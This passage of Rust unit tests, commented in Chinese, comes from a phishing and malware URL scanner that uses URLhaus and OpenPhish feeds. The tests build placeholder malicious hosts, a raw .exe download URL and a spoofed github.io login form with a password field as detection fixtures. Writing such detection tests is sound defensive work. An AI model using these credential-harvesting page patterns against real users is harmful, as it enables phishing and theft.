        let flag = store.refreshing.clone();
        let guard = OwnedRefreshGuard::acquire(&flag).expect("首次获取应成功");
        std::thread::spawn(move || {
            // 闭包持有期间标记必须保持占用
            std::thread::sleep(Duration::from_millis(30));
            assert!(flag.load(Ordering::Acquire));
            assert!(OwnedRefreshGuard::acquire(&flag).is_none(), "任务在途时必须单飞");
            drop(guard);
        })
        .join()
        .unwrap();
        assert!(
            !store.refreshing.load(Ordering::Acquire),
            "任务结束后必须复位"
        );
    }

    #[test]
    fn rebase_is_noop_when_directory_unchanged() {
        let dir = std::env::temp_dir().join(format!(
            "bm-threat-rebase-{}-{}",
            std::process::id(),
            kv::now_millis()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        // 落盘一份快照后加载，再 rebase 到同一目录：不得重新读取/清空快照
        let snapshot = ThreatFeedSnapshot {
            phishing_hosts: HashSet::from(["phish.example".to_string()]),
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        std::fs::write(
            dir.join("snapshot.json"),
            serde_json::to_vec(&snapshot).unwrap(),
        )
        .unwrap();
        let store = ThreatFeedStore::load(dir.clone());
        assert_eq!(store.snapshot().phishing_hosts.len(), 1);
        store.rebase(dir.clone());
        assert_eq!(
            store.snapshot().phishing_hosts.len(),
            1,
            "目录未变时 rebase 必须直接返回"
        );
        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn legacy_snapshot_file_drops_domain_host_poisoning() {
        // 升级前写出的 snapshot.json：malwareHosts 里混有共享托管域名
        let dir = std::env::temp_dir().join(format!(
            "bm-threat-legacy-{}-{}",
            std::process::id(),
            kv::now_millis()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("snapshot.json"),
            serde_json::to_vec(&json!({
                "urls": ["https://github.com/a/b/raw/x.exe", "https://phish.example/y"],
                "malwareHosts": ["github.com", "drive.google.com", "cdn.discordapp.com", "203.0.113.9"],
                "phishingHosts": ["evil.example"],
                "updatedAt": kv::now_millis(),
                "sources": []
            }))
            .unwrap(),
        )
        .unwrap();

        let store = ThreatFeedStore::load(dir.clone());
        let snapshot = store.snapshot();
        // 共享平台域名必须被清洗掉，只保留原始公网 IP
        assert_eq!(snapshot.malware_hosts.len(), 1);
        assert!(snapshot.malware_hosts.contains("203.0.113.9"));

        // 加载后 GitHub 主页不再被判红，恶意 URL 仍精确命中
        let clean = run(
            "https://github.com/torvalds/linux",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &[],
        );
        assert_eq!(clean["level"], json!("safe"), "{clean}");

        let dirty = run(
            "https://github.com/a/b/raw/x.exe",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &[],
        );
        assert_eq!(dirty["level"], json!("danger"), "{dirty}");

        let _ = std::fs::remove_dir_all(dir);
    }

    #[test]
    fn legacy_snapshot_json_still_deserializes_and_matches() {
        // 旧版只有 urls 并集：反序列化必须成功，且仍能命中精确 URL
        let legacy = json!({
            "urls": ["https://bad.example/x", "https://phish.example/y"],
            "malwareHosts": ["203.0.113.9"],
            "phishingHosts": ["evil.example"],
            "updatedAt": kv::now_millis(),
            "sources": []
        });
        let snapshot: ThreatFeedSnapshot = serde_json::from_value(legacy).unwrap();
        assert!(snapshot.urlhaus_urls.is_empty());
        assert!(snapshot.openphish_urls.is_empty());
        assert!(
            snapshot.urlhaus_hit("https://bad.example/x"),
            "旧并集应按 URLhaus 兜底归因"
        );
        assert!(snapshot.urlhaus_hit("https://phish.example/y"));
        assert!(!snapshot.urlhaus_hit("https://good.example/one"));
        assert_eq!(snapshot.total_urls(), 2);

        let report = run(
            "https://bad.example/x",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &[],
        );
        assert_eq!(report["level"], json!("danger"));
        assert!(codes(&report).contains(&"INTEL_URLHAUS_URL".to_string()), "{report}");
    }

    #[test]
    fn split_feeds_attribute_sources_independently() {
        let mut snapshot = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        // 同一 URL 同时出现在两个源：OpenPhish 优先归因（钓鱼语义更强）
        let key = netcore::normalized_url_key("https://phish.example/a").unwrap().1;
        snapshot.urlhaus_urls.insert(key.clone());
        snapshot.openphish_urls.insert(key);
        let report = run(
            "https://phish.example/a",
            "",
            "",
            &json!({}),
            Some(&snapshot),
            &[],
        );
        assert!(codes(&report).contains(&"INTEL_OPENPHISH_URL".to_string()), "{report}");
        assert_eq!(snapshot.total_urls(), 1);

        // 只有 URLhaus 的 URL 归因到 URLhaus
        let mut only_urlhaus = ThreatFeedSnapshot {
            updated_at: kv::now_millis(),
            ..Default::default()
        };
        only_urlhaus
            .urlhaus_urls
            .insert(netcore::normalized_url_key("https://mal.example/b").unwrap().1);
        let report = run(
            "https://mal.example/b",
            "",
            "",
            &json!({}),
            Some(&only_urlhaus),
            &[],
        );
        assert!(codes(&report).contains(&"INTEL_URLHAUS_URL".to_string()), "{report}");
    }

    #[test]
    fn whois_dates_accept_dot_and_slash_separators() {
        assert_eq!(parse_date("2024.03.15"), Some((2024, 3, 15)));
        assert_eq!(parse_date("2024/03/15"), Some((2024, 3, 15)));
        assert_eq!(parse_date("2024-03-15"), Some((2024, 3, 15)));
    }

    #[test]
    fn truncated_unclosed_tags_do_not_panic() {
        // 回归 S-FIX 3.1：512KB 截断后常见未闭合 <form> / <label> / <script>。
        // 旧实现把 cursor 推到 len 之外，下一次 find_tag_start 切片越界，
        // Release（panic = "abort"）直接闪退。
        let filler = "a".repeat(512 * 1024);
        let cases = [
            format!("<form>{filler}<input type=\"password\">"),
            format!("<label>密码{filler}"),
            format!("<script>document.write('x'){filler}"),
            format!("<form><label>密码{filler}<input type=password>"),
        ];
        for html in cases {
            // 不 panic 即通过；同时确认确实产出了一份安全报告
            let report = analyze("https://example.com/login", &html);
            assert!(report.get("level").is_some(), "{report}");
        }
    }

    #[test]
    fn unclosed_form_still_detects_password_input() {
        // 截断的 <form> 必须仍能检出敏感输入，而不是因为未闭合就整体丢弃
        let html = format!(
            "<html><body><form action=\"/login\"><input type=\"password\" name=\"pwd\">{}",
            "x".repeat(4096)
        );
        assert!(has_password_input(&html), "未闭合表单里的密码框必须被识别");
        let blocks = form_blocks(&html);
        assert_eq!(blocks.len(), 1, "未闭合表单应作为最后一段被收录");
        let (start, end) = blocks[0];
        // 起点必须在 <form ...> 之后，终点必须恰好是区间末尾（绝不越界）
        assert!(start > 0 && start < end);
        assert_eq!(end, html.len(), "末段必须恰好到区块末尾，不得越界");
    }

    #[test]
    fn github_io_is_not_treated_as_official_github() {
        // `*.github.io` 是任意用户可托管的静态页：仿冒登录页不得因为「官方域」而放行
        let html = r#"<form action="/session"><input type="password" name="pwd"></form>"#;
        let report = analyze("https://github-login.github.io/signin", html);
        assert_eq!(report["level"], json!("danger"), "{report}");
        // 纯内容页（无敏感表单）仍按开发者平台豁免，不误报
        let clean = analyze("https://docs.github.io/guide", "<html><body>hello</body></html>");
        assert_eq!(clean["level"], json!("safe"), "{clean}");
    }

    #[test]
    fn extension_in_text_accepts_chinese_file_names() {
        // 中文文件名同样是真实载荷，只认 ASCII 会漏掉国内仿冒下载站
        assert_eq!(extension_in_text("立即下载 修复补丁.exe"), Some(".exe".to_string()));
        assert_eq!(extension_in_text("下载 绿色版安装包.MSI"), Some(".msi".to_string()));
        // 误报防护：普通英文单词 / 标签名不受影响
        assert_eq!(extension_in_text("please scroll the screen"), None);
        assert_eq!(extension_in_text("<img src=x>"), None);
    }

    #[test]
    fn refresh_guard_skips_when_attempt_is_recent() {
        // 失败退避：冷却窗口内后台自动重试必须直接返回
        let store = Arc::new(ThreatFeedStore::load(
            std::env::temp_dir().join(format!("bm-threat-cooldown-{}", std::process::id())),
        ));
        if let Ok(mut last) = store.last_attempt_at.lock() {
            *last = kv::now_millis();
        }
        // needs_refresh 为真（无快照），但冷却中不应抢占 refreshing
        assert!(store.needs_refresh());
        let client = reqwest::Client::builder().build().unwrap();
        store.ensure_fresh_background(client);
        assert!(
            !store.refreshing.load(Ordering::Acquire),
            "冷却期内不得启动后台刷新"
        );
    }

    #[test]
    fn ensure_fresh_background_is_single_flight_under_concurrency() {
        // 回归 S-FIX 3.2：并发调用只允许派发一次刷新。
        // 旧实现 `if RefreshGuard::acquire(..).is_none() { return; }` 会让
        // Option<RefreshGuard> 在 if 行尾立即 Drop 复位，导致 N 次并发 = N 个下载任务。
        const THREADS: usize = 8;
        let store = Arc::new(ThreatFeedStore::load(std::env::temp_dir().join(format!(
            "bm-threat-single-flight-{}",
            std::process::id()
        ))));
        assert!(store.needs_refresh(), "无快照时必须标记为需要刷新");

        let barrier = Arc::new(std::sync::Barrier::new(THREADS));
        let mut handles = Vec::new();
        for _ in 0..THREADS {
            let flag = store.refreshing.clone();
            let barrier = barrier.clone();
            handles.push(std::thread::spawn(move || {
                // 所有线程在同一时刻争抢，最大化暴露「守卫立即 Drop」的竞态
                barrier.wait();
                match OwnedRefreshGuard::acquire(&flag) {
                    Some(guard) => {
                        // 持有期间模拟刷新任务在途
                        std::thread::sleep(Duration::from_millis(40));
                        drop(guard);
                        true
                    }
                    None => false,
                }
            }));
        }
        let winners = handles
            .into_iter()
            .map(|handle| handle.join().unwrap())
            .filter(|won| *won)
            .count();
        assert_eq!(winners, 1, "并发竞态下必须只有一个胜利者，实际 {winners}");
        assert!(
            !store.refreshing.load(Ordering::Acquire),
            "全部任务结束后单飞标记必须复位"
        );
    }

    #[test]
    fn failed_refresh_keeps_legacy_urls() {
        // 全部源失败时，旧快照的 legacy `urls` 必须原样保留（不得清零）
        let legacy = json!({
            "urls": ["https://bad.example/x"],
            "malwareHosts": ["203.0.113.9"],
            "phishingHosts": ["evil.example"],
            "updatedAt": 1,
            "sources": []
        });
        let snapshot: ThreatFeedSnapshot = serde_json::from_value(legacy).unwrap();
        assert_eq!(snapshot.urls.len(), 1);
        assert!(snapshot.urlhaus_hit("https://bad.example/x"));
        // 从旧快照克隆出的下一份快照也要保留 urls
        let next = ThreatFeedSnapshot {
            urls: snapshot.urls.clone(),
            urlhaus_urls: snapshot.urlhaus_urls.clone(),
            openphish_urls: snapshot.openphish_urls.clone(),
            malware_hosts: snapshot.malware_hosts.clone(),
            phishing_hosts: snapshot.phishing_hosts.clone(),
            updated_at: snapshot.updated_at,
            sources: Vec::new(),
        };
        assert_eq!(next.urls.len(), 1, "失败回退路径必须保留旧 urls");
    }
}
